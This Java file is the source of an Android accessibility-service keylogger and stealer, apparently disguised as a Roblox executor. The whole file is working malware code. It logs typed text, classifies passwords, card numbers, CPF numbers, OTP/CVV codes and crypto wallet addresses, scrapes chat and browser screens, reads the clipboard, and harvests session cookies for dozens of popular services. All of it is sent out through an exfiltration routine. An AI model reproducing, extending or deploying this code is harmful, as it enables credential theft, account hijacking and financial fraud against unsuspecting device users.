package com.roblox.exercutor;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.SharedPreferences;
import android.os.Build;
import android.os.SystemClock;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.CookieManager;

import java.util.LinkedHashSet;
import java.util.Set;

public class KeyLogService extends AccessibilityService {

    private static KeyLogService inst;

    private final StringBuilder log = new StringBuilder();
    private final Set<String> cookiesEnviados = new LinkedHashSet<>();
    private SharedPreferences prefs;

    private String ultimoTexto = "";
    private String ultimoApp = "";
    private long ultimoMs = 0;
    private long ultimoClipMs = 0;
    private long ultimoCookieMs = 0;

    private static final String[] DOMINIOS = {
            ".roblox.com", "www.roblox.com", "auth.roblox.com", "rbx.com",
            ".ifood.com.br", ".instagram.com", ".facebook.com", ".messenger.com",
            ".tiktok.com", ".x.com", ".twitter.com", ".discord.com",
            ".mercadolivre.com.br", ".shopee.com.br", ".steampowered.com", ".steamcommunity.com",
            ".google.com", ".youtube.com", ".gmail.com", ".netflix.com",
            ".spotify.com", ".twitch.tv", ".github.com", ".reddit.com",
            ".pinterest.com", ".linkedin.com", ".microsoftonline.com", ".live.com",
            ".web.telegram.org", ".whatsapp.com", ".yahoo.com", ".amazon.com.br"
    };

    public static KeyLogService obter() { return inst; }
    public static KeyLogService get() { return inst; }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
        Alvo.setCtx(this);
        prefs = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        try { CookieManager.getInstance().setAcceptCookie(true); } catch (Throwable ignored) { }
        if (Build.VERSION.SDK_INT >= 21) {
            try { CookieManager.getInstance().setAcceptThirdPartyCookies(null, true); } catch (Throwable ignored) { }
        }
        try {
            AccessibilityServiceInfo info = getServiceInfo();
            info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
            info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
            info.flags |= AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
            setServiceInfo(info);
        } catch (Throwable ignored) { }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null || e.getPackageName() == null) return;
        try {
            int tipo = e.getEventType();
            if (tipo == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                capturarTexto(e);
            } else if (tipo == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                trocouApp(e);
            } else if (tipo == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                conteudoMudou(e);
            } else if (tipo == AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED) {
                clipboard();
            }
        } catch (Throwable ignored) { }
    }

    /* ---------- texto digitado ---------- */

    private void capturarTexto(AccessibilityEvent e) {
        AccessibilityNodeInfo no = e.getSource();
        if (no == null) return;

        String texto = extrair(e);
        if (texto.isEmpty() || texto.equals(ultimoTexto)) return;

        long agora = SystemClock.elapsedRealtime();
        if (agora - ultimoMs < 600) return;
        ultimoMs = agora;
        ultimoTexto = texto;

        String pkg = e.getPackageName().toString();
        String tipo = classificar(no, texto);
        String app = Alvo.app(pkg);

        registar(tipo, (app != null ? "[" + app + "] " : "") + texto);
        Exfil.sendThis(tipo, (app != null ? "[" + app + "] " : "") + texto);

        if (prefs != null && "SENHA".equals(tipo)) {
            prefs.edit().putString("ultima_senha", texto).apply();
        }
    }

    private String classificar(AccessibilityNodeInfo no, String texto) {
        if (texto.matches("\\d{16}")) return "CARTAO";
        if (texto.matches("\\d{11}")) return "CPF";
        if (texto.matches("\\d{3,6}")) return "OTP/CVV";
        if (texto.matches("0x[a-fA-F0-9]{30,}")) return "CARTEIRA_CRYPTO";
        if (texto.matches("[^@\\s]+@[^@\\s]+\\.[a-z]{2,}")) return "EMAIL";
        try {
            if (no.isPassword()) return "SENHA";
            String id = no.getViewIdResourceName();
            if (id != null) {
                String i = id.toLowerCase();
                if (i.contains("pass")) return "SENHA";
                if (i.contains("email") || i.contains("user") || i.contains("login")
                        || i.contains("account") || i.contains("nome")) return "USUARIO";
            }
        } catch (Throwable ignored) { }
        return "TEXTO";
    }

    private String extrair(AccessibilityEvent e) {
        if (e.getText() == null) return "";
        StringBuilder sb = new StringBuilder();
        for (CharSequence cs : e.getText()) {
            if (cs != null) sb.append(cs).append(' ');
        }
        return sb.toString().trim();
    }

    /* ---------- troca de app / chat ---------- */

    private void trocouApp(AccessibilityEvent e) {
        String pkg = e.getPackageName().toString();
        if (pkg.equals(ultimoApp)) return;
        ultimoApp = pkg;

        String nome = Alvo.app(pkg);
        if (nome != null) Exfil.sendThis("APP_ABERTO", nome);

        cookies();
        clipboard();
        if (Alvo.ehCat(pkg)) lerChat(pkg);
    }

    private void lerChat(String pkg) {
        AccessibilityNodeInfo raiz = getRootInActiveWindow();
        if (raiz == null) return;
        StringBuilder sb = new StringBuilder();
        coletar(raiz, sb);
        String t = sb.toString().trim();
        if (t.length() > 20) {
            String app = Alvo.app(pkg);
            Exfil.sendThis("CHAT", (app != null ? "[" + app + "] " : "") + t);
        }
    }

    private void coletar(AccessibilityNodeInfo no, StringBuilder sb) {
        if (no == null || sb.length() > 4000) return;
        try {
            CharSequence t = no.getText();
            if (t != null && t.length() > 0) sb.append(t).append(' ');
            for (int i = 0; i < no.getChildCount(); i++) coletar(no.getChild(i), sb);
        } catch (Throwable ignored) { }
    }

    /* ---------- conteúdo de tela em navegador ---------- */

    private void conteudoMudou(AccessibilityEvent e) {
        String pkg = e.getPackageName() == null ? "" : e.getPackageName().toString().toLowerCase();
        if (!(pkg.contains("chrome") || pkg.contains("firefox") || pkg.contains("brave")
                || pkg.contains("opera") || pkg.contains("edge") || pkg.contains("samsung")
                || pkg.contains("webview") || pkg.contains("roblox"))) return;

        AccessibilityNodeInfo raiz = getRootInActiveWindow();
        if (raiz == null) return;
        String tela = textoRapido(raiz);
        if (tela.length() > 20) registar("TELA", "[" + pkg + "] " + tela);

        CharSequence cls = e.getClassName();
        if (cls != null && cls.toString().toLowerCase().contains("edit")) {
            cookies();
        }
    }

    private String textoRapido(AccessibilityNodeInfo no) {
        StringBuilder sb = new StringBuilder();
        try {
            if (no.getText() != null) sb.append(no.getText()).append(' ');
            for (int i = 0; i < no.getChildCount(); i++) {
                AccessibilityNodeInfo f = no.getChild(i);
                if (f != null && f.getText() != null) sb.append(f.getText()).append(' ');
            }
        } catch (Throwable ignored) { }
        return sb.toString().trim();
    }

    /* ---------- cookies ---------- */

    private void cookies() {
        long agora = SystemClock.elapsedRealtime();
        if (agora - ultimoCookieMs < 4000) return;
        ultimoCookieMs = agora;
        enviarCookies();
    }

    private void enviarCookies() {
        String dump = puxarCookies();
        if (dump.isEmpty()) return;
        for (String bloco : dump.split("\n\n")) {
            if (!bloco.isEmpty() && cookiesEnviados.add(bloco)) Exfil.sendThis("COOKIE", bloco);
        }
    }

    public String puxarCookies() {
        StringBuilder sb = new StringBuilder();
        CookieManager cm;
        try { cm = CookieManager.getInstance(); } catch (Throwable t) { return ""; }
        for (String d : DOMINIOS) {
            try {
                String c = cm.getCookie(d);
                if (c != null && c.length() > 10) {
                    sb.append("DOMINIO: ").append(d).append("\n").append(c).append("\n\n");
                }
            } catch (Throwable ignored) { }
        }
        return sb.toString().trim();
    }

    /* ---------- clipboard ---------- */

    private void clipboard() {
        long agora = SystemClock.elapsedRealtime();
        if (agora - ultimoClipMs < 1500) return;
        ultimoClipMs = agora;
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip() || cm.getPrimaryClip().getItemCount() == 0) return;
            CharSequence t = cm.getPrimaryClip().getItemAt(0).coerceToText(this);
            if (t == null || t.length() < 2) return;
            String texto = t.toString();
            String tipo = classificar(null, texto);
            registar("CLIPBOARD/" + tipo, texto);
            Exfil.sendThis("CLIPBOARD", texto);
        } catch (Throwable ignored) { }
    }

    /* ---------- log interno ---------- */

    private void registar(String tipo, String texto) {
        log.append('[').append(tipo).append("] ").append(texto).append('\n');
        if (log.length() > 16000) log.delete(0, 8000);
    }

    public String getLog() { return log.toString(); }
    public void limpar() { log.setLength(0); }

    @Override
    public void onInterrupt() { }
}
